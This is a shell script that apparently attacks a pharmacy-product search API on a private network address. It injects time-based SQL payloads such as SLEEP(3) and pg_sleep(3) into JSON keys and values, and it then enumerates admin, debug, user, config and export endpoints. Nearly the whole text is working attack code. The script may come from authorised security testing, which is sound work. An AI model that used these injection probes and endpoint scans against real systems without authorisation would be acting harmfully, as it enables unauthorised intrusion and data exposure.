B=http://10.64.5.3
t() { # name, json-string-via-stdin file
  echo "--- $1"
  curl -s -m 30 -X POST "$B/api/v1/products/search" -H 'Content-Type: application/json' --data-binary @"$2" -w '\n[HTTP=%{http_code} t=%{time_total}]\n' | head -c 700
}
cat > /tmp/j1.json <<'J'
{"product_data":{"name":"PARACET%"},"product_codes":{"code_value":"658257"}}
J
t "baseline" /tmp/j1.json
cat > /tmp/j2.json <<'J'
{"product_data":{"name":"PARACET%'"}}
J
t "value-quote" /tmp/j2.json
cat > /tmp/j3.json <<'J'
{"product_data":{"name":"PARACET%"}}
J
t "value-quote2" /tmp/j3.json
cat > /tmp/j4.json <<'J'
{"product_data":{"zzz_nokey":"x"}}
J
t "unknown-key" /tmp/j4.json
cat > /tmp/j5.json <<'J'
{"product_data":{"name%' AND SLEEP(3)-- ":"x"}}
J
t "keyname-sqli-sleep" /tmp/j5.json
cat > /tmp/j6.json <<'J'
{"product_data":{"name":"PARACET%' AND SLEEP(3)-- "}}
J
t "value-sqli-sleep-mysql" /tmp/j6.json
cat > /tmp/j7.json <<'J'
{"product_data":{"name":"PARACET%' AND pg_sleep(3)::text-- "}}
J
t "value-sqli-sleep-pg" /tmp/j7.json
cat > /tmp/j8.json <<'J'
{"product_codes":{"code_value":"658257' AND SLEEP(3)-- "}}
J
t "codevalue-sqli-sleep" /tmp/j8.json
cat > /tmp/j9.json <<'J'
{"product_data":{"botplus.generi":"%ceta%"}}
J
t "nested-field" /tmp/j9.json
cat > /tmp/j10.json <<'J'
{"product_data":{"botplus.generi' AND SLEEP(3)-- ":"x"}}
J
t "nested-key-sqli" /tmp/j10.json
echo "=== path enum"
for p in /api/v1/organizations /api/v1/organizations/ /api/v1/users /api/v1/user /api/v1/health /health /api/v1/status /api/v1/version /api/v1/admin /api/v1/debug /api/v1/docs /api/v1/products/codes /api/v1/codes /api/v1/brands /api/v1/laboratories /api/v1/categories /api/v1/stats /api/v1/events /api/v1/jobs /api/v1/export /api/v1/import /api/v1/webhooks /api/v1/config /api/v1/settings /api/v1/organizations/uuid /api/v1/products/import /api/v1/products/export /api/v1/products/batch /api/v1/products/count; do
  printf '%s ' "$p"
  curl -s -m 8 -o /tmp/x.json -w 'HTTP=%{http_code} len=%{size_download} ' "$B$p"
  head -c 120 /tmp/x.json | tr '\n' ' '
  echo
done
echo "### done"
